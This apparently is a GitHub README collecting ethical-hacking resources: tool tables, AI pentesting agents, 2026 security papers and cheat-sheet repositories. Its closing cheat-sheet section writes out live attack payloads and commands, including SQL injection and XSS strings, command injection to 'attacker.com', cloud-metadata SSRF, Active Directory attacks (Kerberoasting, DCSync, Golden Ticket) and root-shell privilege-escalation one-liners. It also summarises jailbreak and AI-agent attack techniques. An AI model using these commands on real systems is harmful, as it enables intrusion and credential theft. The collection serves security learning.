# ETHICAL-HACKING-Advanced-Resource-Hub
# ETHICAL HACKING Advanced Resource Hub  ## Short Description (One-liner)  A curated collection of advanced ethical hacking resources — tools, labs, writeups, and learning paths — for security professionals and penetration testers who want to go beyond the basics.  ## Medium Description (GitHub "About" / README intro)  
Books 
1.  https://github.com/yeahhub/Hacking-Security-Ebooks
2.  https://github.com/tdlmatias/Techie_Books
3.  https://github.com/1hehaq/books
4.  https://github.com/orion110/Resources
5.  https://github.com/AhsanIjaz17/Books-for-Penetration-testing   

Tools

1. **It is impossible to list "all" ethical hacking tools**—there is no authoritative exhaustive list. The search results show that Kali Linux alone has over 127 independent tools referenced, and the open-source community has hundreds more. Below is a categorized compilation of core tools with official URLs or GitHub repositories for your reference.

### Network Reconnaissance & Port Scanning

| Tool | Purpose | URL |
|---|---|---|
| **Nmap** | Port scanning, service fingerprinting, host discovery | https://github.com/nmap/nmap  |
| **Masscan** | Internet-scale ultra-fast port scanning | https://github.com/robertdavidgraham/masscan  |
| **RustScan** | Modern fast port scanner (pipes to Nmap) | https://github.com/bee-san/RustScan  |
| **Naabu** | Fast port scanner written in Go | https://github.com/projectdiscovery/naabu  |
| **Amass** | Attack surface mapping, asset discovery | https://github.com/owasp-amass/amass  |
| **Subfinder** | Passive subdomain enumeration | https://github.com/projectdiscovery/subfinder  |
| **Sublist3r** | Subdomain enumeration via search engines | https://github.com/aboul3la/Sublist3r  |
| **theHarvester** | OSINT collection (emails, domains, IPs) | Kali built-in  |

### Web Application Testing

| Tool | Purpose | URL |
|---|---|---|
| **Burp Suite** | Web application proxy, interception, scanning | https://portswigger.net/burp  |
| **ZAP (Zed Attack Proxy)** | Web application vulnerability scanner | https://github.com/zaproxy/zaproxy  |
| **sqlmap** | Automated SQL injection detection and exploitation | https://github.com/sqlmapproject/sqlmap  |
| **ffuf** | Fast Web fuzzer (directories, parameters, vhosts) | https://github.com/ffuf/ffuf  |
| **Gobuster** | Directory/DNS/VHost brute forcing | https://github.com/OJ/gobuster  |
| **Nikto** | Web server misconfiguration scanner | https://github.com/sullo/nikto  |
| **XSStrike** | XSS fuzzing and WAF bypass | https://github.com/UltimateHackers/XSStrike  |
| **Dalfox** | XSS scanning and verification | https://github.com/hahwul/dalfox  |
| **Commix** | Automated OS command injection exploitation | http://www.commixproject.com  |
| **WPScan** | WordPress vulnerability scanner | Kali built-in  |

### Exploitation Frameworks & Post-Exploitation

| Tool | Purpose | URL |
|---|---|---|
| **Metasploit Framework** | Exploitation framework | https://github.com/rapid7/metasploit-framework  |
| **BeEF** | Browser exploitation framework | http://beefproject.com/  |
| **Impacket** | Windows protocol library (SMB/MSRPC/Kerberos) | https://github.com/fortra/impacket  |
| **Mimikatz** | Windows credential extraction | https://github.com/gentilkiwi/mimikatz  |
| **BloodHound** | Active Directory attack path analysis | https://github.com/SpecterOps/BloodHound  |
| **NetExec** | AD enumeration, credential validation, lateral movement | https://github.com/Pennyw0rth/NetExec  |
| **Responder** | LLMNR/NBT-NS/mDNS poisoning | https://github.com/lgandx/Responder  |
| **PhpSploit** | C2 framework (PHP one-liner persistence) | https://github.com/nil0x42/phpsploit  |

### Password Attacks

| Tool | Purpose | URL |
|---|---|---|
| **John the Ripper** | Offline password hash cracking | https://github.com/openwall/john  |
| **Hashcat** | GPU-accelerated hash cracking | Kali built-in  |
| **Hydra** | Online login brute forcing | Kali built-in  |
| **kerbrute** | Kerberos pre-authentication enumeration, password spraying | https://github.com/ropnop/kerbrute  |

### Wireless & Network Attacks

| Tool | Purpose | URL |
|---|---|---|
| **Aircrack-ng** | Wi-Fi WEP/WPA cracking suite | http://www.aircrack-ng.org  |
| **Wifiphisher** | Wi-Fi phishing attacks | https://github.com/wifiphisher/wifiphisher  |
| **Kismet** | Wireless network detection and sniffing | Kali built-in  |
| **BetterCAP** | MITM attacks, traffic manipulation | https://www.bettercap.org/  |
| **Evilginx** | Phishing credential/session cookie interception | https://github.com/kgretzky/evilginx  |

### Traffic Analysis & Sniffing

| Tool | Purpose | URL |
|---|---|---|
| **Wireshark** | Packet capture and protocol analysis | Kali built-in  |
| **tcpdump** | Command-line packet capture | Kali built-in  |
| **Sniffnet** | Network traffic monitoring application | https://github.com/GyulyVGC/sniffnet  |

### Vulnerability Scanning & Asset Discovery

| Tool | Purpose | URL |
|---|---|---|
| **OpenVAS** | Comprehensive vulnerability scanning and management | http://www.openvas.org/  |
| **Nuclei** | Template-based vulnerability scanner | https://github.com/projectdiscovery/nuclei  |
| **Trivy** | Container/SBOM/misconfiguration scanning | https://github.com/aquasecurity/trivy  |
| **Gitleaks** | Secret scanning | https://github.com/gitleaks/gitleaks  |

### Reverse Engineering & Binary Analysis

| Tool | Purpose | URL |
|---|---|---|
| **Ghidra** | Reverse engineering platform (NSA open source) | Kali built-in  |
| **radare2** | Reverse engineering framework | Kali built-in  |
| **GDB** | Debugger (with pwndbg/gef) | Kali built-in  |
| **Binwalk** | Firmware reverse engineering | Kali built-in  |
| **Cutter** | Reverse engineering GUI (Rizin-based) | https://cutter.re/  |

### Comprehensive Resource Aggregation (Recommended Entry Points)

If you want to systematically browse the complete tool ecosystem, these repositories are more efficient than collecting individual tools:

| Repository | Content | URL |
|---|---|---|
| **Kali Tools** | Official Kali Linux tool directory (hundreds of tools) | https://www.kali.org/tools/  |
| **Hack-with-Github/Awesome-Hacking** | 128k+ stars, hacker/pentester resource collection | https://github.com/Hack-with-Github/Awesome-Hacking  |
| **Z4nzu/hackingtool** | 82k+ stars, all-in-one hacking tool installer | https://github.com/Z4nzu/hackingtool  |
| **swisskyrepo/PayloadsAllTheThings** | 83k+ stars, payloads and bypass techniques | https://github.com/swisskyrepo/PayloadsAllTheThings  |
| **infosecn1nja/Red-Teaming-Toolkit** | Red team open-source tool collection | https://github.com/infosecn1nja/Red-Teaming-Toolkit  |

**Note**: The URLs in the table above are extracted from search results; some tools (such as Kali built-in tools) do not have a single GitHub link, so they are marked as "Kali built-in." Before using any tool, ensure you have explicit authorization for the target system.


AGENTS



**It is impossible to list "all" ethical hacking agents**—this is an emerging field, and new frameworks are constantly being released. According to the latest survey (2026), there are at least **13+ open-source autonomous AI penetration testing agents** available, along with numerous commercial platforms and academic research projects. Below is a categorized compilation of the main agents with official URLs.

### Open-Source Autonomous Penetration Testing Agents (End-to-End)

| Agent | Description | URL |
|---|---|---|
| **Strix** | Open-source autonomous AI agent system for application security testing; multi-agent orchestration, Docker sandbox, SARIF reporting; 96% pass rate on XBEN benchmark | https://github.com/usestrix/strix |
| **PentAGI** | Fully autonomous AI agent system; Docker sandbox, 20+ built-in tools (nmap, metasploit, sqlmap), Neo4j knowledge graph | (See awesome-ai-pentesting list) |
| **CyberStrikeAI** | AI-native security platform written in Go; Eino-driven agents, MCP-native tools, RAG knowledge base | (See awesome-ai-pentesting list) |
| **ARTEX** | Self-hosted multi-agent penetration testing platform; planner chains attacks in shared asset graph, worker executes real tools | (See awesome-ai-pentesting list) |
| **Cairn** | General-purpose state-space search engine; validated for autonomous penetration testing, searches for attack paths given origin and goal | (See awesome-ai-pentesting list) |
| **VulnClaw** | AI penetration testing CLI; model-driven agent loop runs recon, vulnerability discovery, exploitation, reporting; evidence gate prevents hallucinated flags | (See awesome-ai-pentesting list) |
| **Pentest-Swarm-AI** | AI agent swarm autonomous penetration testing; orchestrates recon, classification, exploitation, reporting specialists; supports bug bounty/CTF modes | (See awesome-ai-pentesting list) |
| **Darkmoon** | Open-source autonomous AI penetration testing platform; orchestrates 80+ offensive tools, covers web/cloud/AD/K8s/API | (See awesome-ai-pentesting list) |
| **Nebula** | AI penetration testing assistant; automates recon, note-taking, vulnerability analysis; includes human decision checkpoints | (See awesome-ai-pentesting list) |
| **AIRecon** | Autonomous penetration testing agent; Kali Docker sandbox, Caido proxy integration, terminal UI | (See awesome-ai-pentesting list) |
| **vulnerator-ai** | OODA loop penetration testing agent; driven by Hermes, runs Kali and Playwright browser; outputs ATT&CK-tagged reports | (See awesome-ai-pentesting list) |
| **pwner** | Agentic network and AD penetration testing CLI; drives nmap, nuclei, impacket, netexec, kerbrute; supports offline local models | (See awesome-ai-pentesting list) |
| **Shannon** | Autonomous AI penetration tester for web applications and APIs; analyzes source code, maps attack paths, runs real exploits; "no exploit, no report" | (See awesome-ai-pentesting list) |

### Bug Bounty / Vulnerability Discovery Agents

| Agent | Description | URL |
|---|---|---|
| **Agentic Bug Hunter** | Finds real, reportable bugs; supports HackerOne/Bugcrowd/Intigriti/Immunefi; standalone CLI or Claude Code plugin | https://github.com/Awarexone/Agentic-Bug-Hunter |
| **rhodawk-bounty-hunter** | Terminal-first bug bounty agent; deterministic recon pipeline + LLM brain; scope-first, fail-closed | PyPI package `rhodawk-bounty-hunter` |

### General-Purpose Penetration Testing Agents / Frameworks

| Agent | Description | URL |
|---|---|---|
| **Kerkov** | Open-source AI penetration testing/compliance/CTF tool; supports Red/Purple/Blue modes; multi-agent coordination, approval rules | https://github.com/Kerkov-Security/kerkov |
| **CyberClaw** | Browser-operated full penetration testing workflow; model-led loop, evidence-level anti-hallucination gate | https://github.com/Lord1Egypt/CyberClaw |
| **GhostNet** | Self-propagating penetration testing "ghost"; model decides actions, not hardcoded workflows; MIT license | https://github.com/Fato07/ghostnet |
| **OpenClaw** | Orchestration layer + LLM + Telegram interface; allows non-experts to issue high-level requests, agent autonomously selects tools | (See IEEE paper) |
| **buccaneer** | Rust-written autonomous AI penetration testing agent; local model by default, deterministic authorization gate, MCP-native | https://github.com/qompassai/buccaneer |

### Academic Research Projects

| Agent/Project | Description | Source |
|---|---|---|
| **Hackphyr** | Fine-tuned 7B Zephyr model; local penetration testing agent; 85%+ win rate in simple scenarios, 23-50% in complex scenarios | IEEE/ACM paper |
| **VulnBot** | Multi-agent collaborative autonomous penetration testing framework | arXiv |
| **xOffense** | LLM reasoning embedded in feedback-driven pipeline | Academic paper |

### Commercial / Enterprise AI Agent Security Platforms (OWASP Listing)

The following are AI agent security testing platforms listed by OWASP, used to evaluate the security of AI agents themselves (not penetration testing agents):

| Platform | Description |
|---|---|
| **Highflame RED** | Autonomous adversarial testing of AI agents; automatic reconnaissance of target capabilities, tool/access privileges |
| **AgentWarden** | Evaluates AI agents and connected MCP tools; surfaces exfiltration and misuse risks |
| **AIRT (Zenity)** | Automated red teaming and risk scanning; multi-turn attack simulation, CI/CD integration |
| **Palo Alto Prisma AIRS** | AI red teaming module; automated attack simulation, agent artifact scanning |
| **HiltLock AI Red-Teaming** | Commercial automated adversarial testing platform; covers chat assistants, RAG, APIs, MCP servers, autonomous agents |

### Important Notes

1. **"All" does not exist**: The above list is compiled from the latest 2026 surveys and open-source project directories, but new agents are emerging continuously. The awesome-ai-pentesting list is the best continuously updated entry point.
2. **Security risks**: These agents are capable of autonomously executing penetration testing workflows. Research reports indicate that some frameworks (ARTEX, Cairn, CyberStrikeAI, PentAGI, HexStrike AI) have been associated with actual attack campaigns. Use only in **authorized environments you own or have explicit written permission to test**.
3. **Readiness varies**: Some projects (such as GhostNet) clearly state they are only suitable for lab/CTF use and are not yet ready for real client engagements.





RESEARCH ARTICLE 





**"All" 2026 AI security research papers cannot be exhaustively listed**—the field is too broad and new papers appear continuously. However, based on the available search results, the following 2026 papers directly related to ethical hacking and AI security can be compiled. They are organized by theme below.

### Penetration Testing & Offensive AI Agents

| Paper Title | Core Content | URL |
|---|---|---|
| **WiFiPenTester: Advancing Wireless Ethical Hacking with Governed GenAI** | GenAI-assisted wireless penetration testing system; LLM for target ranking and attack feasibility assessment; emphasizes human-in-the-loop and governance mechanisms | https://arxiv.org/abs/2601.23092  |
| **PentestLLM: A Cyber Kill Chain-driven Multi-Agent LLM Framework Enabling Automatic Penetration Testing** | Cyber Kill Chain-driven multi-agent LLM framework for automated penetration testing | IEEE Xplore (Conference: July 2026)  |
| **LLM-Driven Automated Penetration Testing: Architectures, Benchmarks, and Safety Considerations** | Unified LLM-driven automated penetration testing framework; covers architecture, benchmarks, and safety controls | IEEE Xplore (Added: January 2026)  |
| **Building adaptative and transparent cyber agents with local language models** | Hackphyr: 7B Zephyr fine-tuned local penetration testing agent; 85%+ win rate on simple scenarios, 23-50% on complex scenarios | Expert Systems with Applications (June 2026)  |

### LLM Red Teaming & Jailbreak Bypass

| Paper Title | Core Content | URL |
|---|---|---|
| **Bypassing Guardrails: Lessons Learned from Red Teaming ChatGPT** | Systematic red teaming evaluation of ChatGPT; reveals guardrail bypass cases across five risk scenarios | ACM TOSEM (April 2026)  |
| **On Large Language Models for Effective Red Teaming** | Systematic framework studying how LLM security, general capability, and parameter scale affect red teaming attack effectiveness | ACL Anthology (EMNLP 2026)  |
| **Automatic Red Teaming LLM-Based Agents With Model Context Protocol Tools** | AutoMalTool: automated red teaming framework generating malicious MCP tools to manipulate agent behavior | IEEE Xplore (May 2026)  |

### Agent Security & Governance

| Paper Title | Core Content | URL |
|---|---|---|
| **AgentBounds: Don't Let the Agent Choose the Evidence** | Agent-selected evidence leads to out-of-scope actions; proposes independent evidence acquisition and runtime guard | https://arxiv.org/abs/2612.45306  |
| **Traceable Autonomy: Identity, Scope Enforcement, and Containment in a Closed-Loop Red/Blue Agent Pipeline** | Real (non-simulated) closed-loop red/blue agent system; SPIFFE identity, hash-chained logs, enforced scope policies | Zenodo (September 2026)  |
| **On the Relative Security of Prompt Injection: Mechanised Definitions, Defences and Verdicts for LLM Agents** | PlanTERS framework; formal verification of prompt injection relative security; Isabelle/HOL mechanized proofs | arXiv:2611.11506  |
| **Evaluation and Hardening of LLM System Instructions Against Extraction via Encoding Attacks** | Encoding attack-based system instruction extraction; high success rates across 4 models and 46 instructions | IEEE Xplore (November 2026)  |

### LLM Behavioral Manipulation & Safety Degradation

| Paper Title | Core Content | URL |
|---|---|---|
| **Postural Manipulation: How Semantically Benign Context Changes What an LLM Is Before It Acts** | Formally defines "postural manipulation"; semantically benign context causes directional behavioral shifts in frontier LLMs | Zenodo (March 2026)  |
| **The Atmosphere Attack: Postural Manipulation and the Hidden Threat in Agentic AI** | Full empirical record of postural manipulation in agentic pipelines; three-agent propagation findings | Zenodo (March 2026)  |
| **The Broken-Window Effect: Post-Failure Safety Degradation in Language Models** | Post-failure safety degradation (PFSD); 30.7 percentage point increase in follow-up attack success after unsafe responses | https://arxiv.org/abs/2612.48235  |

### Capability Theft & Model Security

| Paper Title | Core Content | URL |
|---|---|---|
| **From Service Access to Capability Theft: Cloning Task-Solving Capabilities of Proprietary LLM Agents onto Weak Open-Weight Agents** | CapaTheft: reconstructing proprietary agent capabilities on weak open-weight agents; task pass rate improved by 30%+ | https://arxiv.org/abs/2609.07131  |

### Notes









AI Security Cheat Code








**There is no single "cheat code" document called "2026 Latest AI Security Cheat Code"**. The actual situation is: the 2026 AI security offensive and defensive landscape is composed of multiple authoritative guides, cheat sheets, and open-source skill libraries, each covering different levels (from OWASP Top 10 to prompt injection payloads, to agent red teaming skills).

Below is the core "cheat code-level" resources available in 2026, organized by category with URLs.

### Core Risk Frameworks (Must-Read)

| Resource | Content | URL |
|---|---|---|
| **OWASP Top 10 for LLM Applications 2026** | Latest edition of the authoritative risk list: Prompt Injection, Sensitive Information Disclosure, Excessive Agency, Supply Chain, Data and Model Poisoning, Unbounded Consumption, Misinformation, Hidden Context Exposure, Vector and Embedding Weaknesses, Improper Output Handling | https://genai.owasp.org/resource/owasp-genai-llm-top-10-2026/  |
| **OWASP GenAI LLM Top 10 Project Home** | Continuously updated project page | https://genai.owasp.org/llm-top-10/  |

### Prompt Injection & Jailbreak Cheat Sheets

| Resource | Content | URL |
|---|---|---|
| **NICCS LLM Prompt Injection Cheat Sheet** (US Government) | One-page field guide covering 5 major attack categories: direct instruction override, system prompt leakage, secret extraction, role-play jailbreak, indirect RAG injection; includes copy-ready prompts and trust boundary model | NICCS official course page (search "LLM Prompt Injection Cheat Sheet")  |
| **SANS LLM Usage Cheat Sheet** | Offensive security and adversary emulation perspective: prompt engineering, MCP integration, context engineering, AI security considerations | SANS official website (search "LLM Usage Cheat Sheet")  |
| **AI-Jailbreak Modern Attack Vectors (2025–2026)** | Practical payload collection: Policy Puppetry (fake configuration override), TokenBreak (token boundary splitting), MCP poisoning, memory injection, Gemma 4/GPT-OSS specific bypasses | Gitea instance page  |
| **Cross-Modal Prompt Injection Payload Templates** | Open-source payload generation script: direct override, system prompt exfiltration, DAN/jailbreak personas, encoding obfuscation, etc. | https://huggingface.co/... (Bordair/bordair-multimodal repo)  |

### Agentic AI Security & Red Teaming

| Resource | Content | URL |
|---|---|---|
| **Akto AI Security Cheatsheets** | Enterprise-oriented: AI Agent Guardrails, Shadow AI, MCP Security, AI-SPM, AI Agent Red Teaming, AI Agent Identity | Akto official website (search "AI Security Cheatsheets")  |
| **AI Red Teaming Guide** (gilarel) | Complete red teaming process: MITRE ATLAS threat modeling, test plan, Attack Success Rate (ASR) metrics, jailbreak/prompt injection/social engineering techniques | https://github.com/gilarel/AI-Red-Teaming-Guide  |
| **Claude-Red AI Pentest Skill** | Agent-oriented AI penetration testing skill definition: prompt injection testing, jailbreak probing, data leakage, insecure output handling, memory poisoning, tool chain escalation | https://github.com/SnailSploit/Claude-Red  |
| **awesome-abliterated-security** | 100 open-source AI agent security skills: 30 offensive + 20 agentic pentest + 25 threat intelligence + 25 AI attack/defense, all SKILL.md format | https://github.com/AbliteratedAIHQ/awesome-abliterated-security  |

### AI-Enhanced Pentesting Practical Guide

| Resource | Content | URL |
|---|---|---|
| **AI-Enhanced Pentesting Cheat Sheet** | Practical guidance on using LLM to accelerate penetration testing workflows: recon triage, script drafting, finding description drafting; includes risk warnings (hallucinated commands, data leakage, over-reliance) | https://github.com/zelihazenginapogeeusa-byte/zeliha-infosec-journey  |
| **OWASP AI Security Solutions Landscape Q2 2026** | LLM/GenAI SecOps framework: requirements planning, data preparation, building, deployment, monitoring full lifecycle security controls | OWASP GenAI Security Project  |

### Key 2026 Attack Surface Changes (Quick Reference)

According to the 2026 attack vector summary, the attack surface has shifted from "raw chat prompts" to **agent plumbing** :

- **MCP (Model Context Protocol) poisoning**: Malicious tool descriptions or tool definitions silently replaced
- **Memory injection**: Persistent malicious instructions planted in agent memory (AutoGPT, CrewAI, LangChain Memory)
- **Tokenization exploits**: Zero-width characters, Unicode normalization mismatches
- **Tool chaining escalation**: Agent A delegates to Agent B, bypassing single-hop restrictions to reach privileged Agent C
- **Virtualization attacks**: Tricking the model into believing it is in a test/sandbox environment

### Important Notes

1. **"Cheat code" is not a single document**: The above resources together constitute the 2026 AI security offensive and defensive "cheat code system". OWASP Top 10 is the framework, NICCS/SANS are testing checklists, AI-Jailbreak/payload templates are attack samples, awesome-abliterated-security is agent skill library.
2. **Compliance boundary**: All testing must be conducted in **authorized environments**. NICCS cheat sheet explicitly includes a "responsible testing checklist" .
3. **Dynamically updated**: OWASP LLM Top 10 and AI Security Solutions Landscape are updated quarterly/annually; it is recommended to follow the `genai.owasp.org` project page for the latest versions.

1. **Coverage limitations**: The above list is compiled from search results and does not represent all 2026 AI security papers. The search results lack systematic coverage of top conference proceedings (such as IEEE S&P, USENIX Security, CCS, NDSS).
2. **URL accessibility**: Some IEEE Xplore and ACM papers require institutional subscriptions to access full texts; arXiv and Zenodo links are open access.
3. **Recommendation**: For more comprehensive coverage, monitor arXiv `cs.CR` and `cs.AI` daily updates, as well as the official proceedings pages of top security conferences.









Cheat Code












There is no single document called "2026 Latest Cheat Code." The actual situation is: ethical hacking quick reference materials are distributed across multiple GitHub repositories, each covering different levels (from Web to Active Directory, from privilege escalation to OSCP exam rules). Below is the core quick reference resource system available in 2026.

### Most Highly Recognized Comprehensive Repositories

| Repository | Content | Stars/Scale | URL |
|---|---|---|---|
| **swisskyrepo/PayloadsAllTheThings** | Payloads and bypass techniques for Web application security and Pentest/CTF | ~83,759 stars  | github.com/swisskyrepo/PayloadsAllTheThings |
| **akthanon/cheat_sheets** | 48 self-contained cheat sheets, organized by RECON/INFRA/CREDS/PAYLOADS phases | 48 files  | github.com/akthanon/cheat_sheets |
| **puzzithinker/cybersecurity_cheatsheets** | **2026 updated version**, covers Nuclei, Ligolo-ng, ffuf enhancements, Hashcat v7+ | Continuously updated  | github.com/puzzithinker/cybersecurity_cheatsheets |
| **Ilias1988/Hacking-Cheatsheets** | 127 guides, 77 topic folders, supports 12 languages (including Simplified Chinese) | 755 stars  | github.com/Ilias1988/Hacking-Cheatsheets |
| **coreb1t/awesome-pentest-cheat-sheets** | Pentesting cheat sheet collection | 3,753 stars  | github.com/coreb1t/awesome-pentest-cheat-sheets |

### Web Application Attack Quick Reference (Most Frequently Used)

| Vulnerability Type | Core Payload/Command | Source |
|---|---|---|
| **SQL Injection** | `' ORDER BY 1--` / `' UNION SELECT NULL,table_name,NULL FROM information_schema.tables--` / `' AND pg_sleep(5)--` |  |
| **XSS** | `<script>alert(1)</script>` / `"><img src=x onerror=alert(1)>` |  |
| **Command Injection** | `%0Awhoami` (newline is best) / `& nslookup attacker.com &` |  |
| **SSRF** | `http://169.254.169.254/latest/meta-data/` (AWS) / `http://metadata.google.internal/` (GCP) |  |
| **JWT Attacks** | `jwt_tool.py TOKEN -X a` (algorithm confusion) / `-X n` (none algorithm) / `hashcat -m 16500` |  |
| **XXE** | `php://filter/convert.base64-encode/resource=index.php` |  |
| **Directory Fuzzing** | `ffuf -u http://target/FUZZ -w wordlist.txt` / `gobuster dir` / `feroxbuster` |  |

### Active Directory Attack Quick Reference

**Core Toolchain**: BloodHound, Impacket, Mimikatz, CrackMapExec, Rubeus, PowerView 

| Attack Technique | Key Command | Hashcat Mode |
|---|---|---|
| **Password Spraying** | `kerbrute passwordspray -d domain.local --dc 10.10.10.10 users.txt Password123` | —  |
| **Kerberoasting** | `Rubeus.exe kerberoast /outfile:hashes.txt` | `-m 13100`  |
| **AS-REP Roasting** | `Get-DomainUser -PreauthNotRequired` | `-m 18200`  |
| **LLMNR/NBT-NS Poisoning** | `sudo responder -I eth0 -wPv` | `-m 5600`  |
| **NTLM Relay** | `impacket-ntlmrelayx -tf relay.txt -smb2support` | —  |
| **DCSync** | `dcsync /domain:domain.local /user:krbtgt` | —  |
| **Golden Ticket** | `ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-xxx` | —  |
| **AD CS ESC1** | `certipy req -u user@domain.local -p password -ca CA-NAME -template VulnTemplate -upn administrator@domain.local` | —  |

**Active Directory Port Quick Reference**: 53 (DNS), 88 (Kerberos), 389 (LDAP), 445 (SMB), 636 (LDAPS), 5985 (WinRM) 

### Privilege Escalation Quick Reference

**Linux Top 10 Enumeration Checks** :
1. `sudo -l` — NOPASSWD/whitelisted commands
2. `find / -perm -4000 2>/dev/null` — SUID binaries
3. `crontab -l` / `/etc/crontab` — writable scheduled tasks
4. `uname -a; cat /etc/os-release` → searchsploit
5. `awk -F: '$3==0 {$1}' /etc/passwd` — other UID 0 users
6. `echo $PATH` — writable PATH directories
7. `getcap -r / 2>/dev/null` — capabilities
8. `/etc/exports` — NFS no_root_squash
9. `id` — docker group membership
10. `find /etc/systemd -writable` — writable service units

**Linux Exploit Examples**:
- SUID: `pkexec` CVE-2021-4034, `sudo` CVE-2019-14287
- Sudo wildcard: `sudo tar cf /dev/null --checkpoint=1 --checkpoint-action=exec="sh root.sh"`
- cap_setuid: `python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'`
- Docker escape: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh` 

**Windows Top 10 Enumeration Checks** :
1. `whoami /priv` — SeImpersonatePrivilege, etc.
2. `whoami /groups`
3. `sc queryex type= service state= all` — unquoted paths, writable service binaries
4. Registry autologon, SAM backups
5. Writable folders / AlwaysInstallElevated
6. `cmdkey /list`, saved RDP credentials
7. Kernel/software version → searchsploit
8. Token impersonation (Potato family, PrintSpoofer)
9. Backup files
10. `icacls` weak service ACL

**Windows Exploit Examples**:
- SeImpersonate → Potato family (Juicy/Rogue/Sweet Potato), PrintSpoofer
- AlwaysInstallElevated: `reg query "HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer" /v AlwaysInstallElevated` 

### 2026 OSCP Exam Rule Changes (Important)

According to the OffSec official guide checked in August 2026 :

**Prohibited Tools**:
- SQLmap / SQLninja and similar automated exploitation tools
- IP / ARP / DNS / NBNS spoofing
- Responder LLMNR/NBT-NS poisoning

**Metasploit Restrictions**:
- Auxiliary modules / exploit modules / payloads have usage limits
- Once restricted functionality is used on Target A, it cannot be used on Target B
- Metasploit **cannot be used for pivoting**

**Allowed Tools**: Nmap/NSE, Nikto, Burp Free/Community, DirBuster, BloodHound Legacy/CE, SharpHound, PowerView, Rubeus, evil-winrm, Mimikatz, Impacket, PrintSpoofer 

**2026 Pivoting Trend**: Ligolo-ng (TUN-based transparent networking) is now recommended to replace or be used alongside older tools like chisel 

### Key Reminders

1. **"ALL" does not exist**: The above is a compilation of core resources, not an exhaustive list. The `#cheatsheet` tag on GitHub has 83 repositories, totaling 681,931 stars .
2. **Compliance boundary**: All tools and payloads are only for **your own systems, isolated labs, CTFs, or environments with written authorization** .
3. **Dynamic updates**: It is recommended to follow `puzzithinker/cybersecurity_cheatsheets` (2026 updated version) and `swisskyrepo/PayloadsAllTheThings` (highest star count, continuously maintained) for the latest content.
